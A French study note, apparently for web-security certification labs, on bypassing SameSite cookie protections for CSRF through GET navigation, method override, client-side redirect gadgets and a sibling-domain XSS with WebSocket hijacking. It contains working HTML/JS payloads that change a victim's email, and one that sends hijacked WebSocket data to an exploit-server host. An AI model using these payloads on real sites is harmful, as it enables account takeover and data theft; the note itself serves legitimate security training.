---
tags: [bscp, client-side, csrf, samesite]
niveau: practitioner
statut: en cours
---
# CSRF - Bypass des cookies SameSite

## En bref
- `SameSite` est une défense navigateur. Le serveur déclare l'attribut sur son cookie, le navigateur décide quand l'envoyer.
- Trois niveaux : `Strict` (jamais cross-site), `Lax` (seulement navigation top-level en GET), `None` (toujours, exige `Secure`).
- Depuis 2021, Chrome applique `Lax` par défaut aux cookies sans attribut explicite, avec une tolérance de 2 minutes pour les POST top-level juste après l'authentification.
- Chaque niveau se contourne : Lax via method override, Strict via gadget same-site ou domaine frère.

## Site vs origine
La portée de SameSite repose sur l'eTLD+1, pas sur l'origine.
- `app.example.com` et `cms.example.com` : même site, origines différentes.
- `example.com` et `example.co.uk` : sites différents, eTLD+1 différents.

Deux sous-domaines frères comptent comme same-site. Une faille sur un sibling (XSS, open redirect, CRLF) permet d'émettre une requête same-site vers l'application cible : SameSite ne retient pas les cookies.

## Détection
1. Lire le `Set-Cookie` du cookie de session : noter l'attribut `SameSite`.
2. Sans attribut, supposer le défaut Lax (Chrome). Confirmer avec un essai dans le navigateur.
3. Caractériser la méthode HTTP de l'action sensible. Un GET accepté sur une action state-changing est un point faible immédiat.
4. Chercher un sibling exploitable (sous-domaine partageant l'eTLD+1 avec la cible) : XSS reflétée, open redirect, CRLF.
5. Chercher un gadget same-site côté client : redirection JS qui construit son URL depuis la query string.

## Variantes et exploits

### SAMESITE-1 - Lax, GET direct
Si l'action sensible accepte GET, Lax autorise l'envoi du cookie sur une navigation top-level. L'exploit tient en une ligne.

```html
<!-- SAMESITE-1 lax via GET top-level -->
<script>
  document.location = "https://<lab-id>.web-security-academy.net/my-account/change-email?email=pwned@attacker-exploit.net";
</script>
```

### SAMESITE-2 - Lax, method override
Certains frameworks (Symfony, Laravel partiel, Spring HiddenHttpMethodFilter) acceptent `_method` ou `X-HTTP-Method-Override` pour routage. Le serveur traite la requête comme un POST pour le routage, mais la validation CSRF regarde parfois le verbe réel (`GET`). Résultat : handler POST exécuté sans jeton validé.

| Framework | Déclencheur | Priorité |
| --- | --- | --- |
| Symfony | `?_method=POST` ou `?_method=PUT` dans la query | verbe routé prend le pas |
| Spring (filtre activé) | champ `_method` en formulaire | idem |
| Laravel | champ `_method` dans un formulaire POST | ne s'applique pas à un GET top-level |

```html
<!-- SAMESITE-2 lax via method override -->
<script>
  document.location = "https://<lab-id>.web-security-academy.net/my-account/change-email?_method=POST&email=pwned@attacker-exploit.net";
</script>
```

### SAMESITE-3 - Strict, gadget de redirection côté client
Une redirection côté client est, pour le navigateur, une requête autonome same-site. Elle emporte tous les cookies du site, Strict inclus.

Cas typique : un script sur la cible fait `window.location = '/post/' + urlParams.get('postId')`. L'attaquant contrôle `postId`, qui peut contenir une séquence de traversée pour pointer vers l'endpoint sensible.

```html
<!-- SAMESITE-3 strict via gadget client-side redirect -->
<script>
  document.location = "https://<lab-id>.web-security-academy.net/post/comment/confirmation?postId=1/../../my-account/change-email?email=pwned%40attacker-exploit.net%26submit=1";
</script>
```
Payload de `postId` :
```
1/../../my-account/change-email?email=pwned%40attacker-exploit.net%26submit=1
```
- `%26` au lieu de `&` pour éviter que `&submit=1` soit interprété comme un deuxième query param de `/post/comment/confirmation`. Sans ça, `searchParams.get("postId")` perd `submit=1`.
- Après décodage par `searchParams.get`, la valeur devient `1/../../my-account/change-email?email=pwned@attacker-exploit.net&submit=1`.
- Le navigateur normalise `/post/1/../../my-account/change-email?...` en `/my-account/change-email?...`.

### SAMESITE-4 - Strict, sibling domain via XSS + CSWSH
Une XSS reflétée sur un sibling (ex `cms-<lab-id>...`) exécute du JS sur un domaine same-site vis-à-vis de la cible. Le script peut alors ouvrir une WebSocket vers la cible : le handshake est une requête same-site, Strict envoie le cookie de session.

```js
// SAMESITE-4 strict via CSWSH same-site
var ws = new WebSocket("wss://<lab-id>.web-security-academy.net/chat");
ws.onmessage = function(e) {
    fetch("https://<exploit-id>.exploit-server.net/exfil?d=" + encodeURIComponent(e.data));
};
ws.onopen = function() { ws.send("READY"); };
```
Injection du script dans la XSS reflétée du sibling, URL-encodée entièrement dans le paramètre vulnérable :
```html
<!-- SAMESITE-4 lancement depuis l'exploit server -->
<script>
  document.location = "https://cms-<lab-id>.web-security-academy.net/login?username=<SCRIPT_URL_ENCODE>&password=x";
</script>
```

### SAMESITE-5 - Variantes de gadgets same-site
Quand il n'y a pas de redirection JS exploitable, chercher :
- Un open redirect côté serveur sur la cible : la première requête est cross-site mais la cible du 302 est same-site, ce qui n'aide pas directement. L'open redirect côté client, lui, marche.
- Un postMessage receiver vulnérable qui émet une requête depuis la cible.
- Un iframe ou un worker qui déclenche une navigation top-level sur la cible.

## Pièges
- Un `<img>` suffit pour un POST cross-site en `SameSite=None`. Pour `Lax` ou `Strict`, basculer sur une navigation top-level : `<form>` auto-submit ou `document.location = ...`.
- `document.location = ...` quitte la page. Impossible d'enchaîner plusieurs requêtes depuis la même page après cette ligne. Pour chaîner, garder une page active avec `<form method="POST">` auto-submit, ou faire les requêtes préalables via `<img>` et déclencher la navigation dans `onerror`.
- Tolérance de 2 minutes Chrome : un cookie sans attribut explicite, fraîchement posé, reste envoyé en POST top-level cross-site pendant 2 minutes. Un lab peut passer dans cette fenêtre et paraître exploitable alors qu'il ne l'est pas en vrai. Attendre et retester.
- Le gadget SAMESITE-3 exige que la route cible accepte GET avec les paramètres nécessaires. Vérifier en Repeater avant de monter l'exploit.
- Pour SAMESITE-4, le sibling doit renvoyer un `Content-Type` qui laisse le navigateur interpréter la réponse comme HTML (`text/html`). Un JSON reflété échoue même avec une XSS logique.

## Labs liés
- *SameSite Lax bypass via method override* (voir [[CSRF]], Lab 7).
- *SameSite Strict bypass via client-side redirect* (Lab 8).
- *SameSite Strict bypass via sibling domain* (Lab 9).

## Liens
- [[CSRF]] : note principale.
- [[WebSockets]] : détail du CSWSH pour SAMESITE-4.
- [[XSS]] : la XSS reflétée qui sert de porte d'entrée sur le sibling.
- [[Payloads-cheatsheet]] : références `CSRF-S*`.
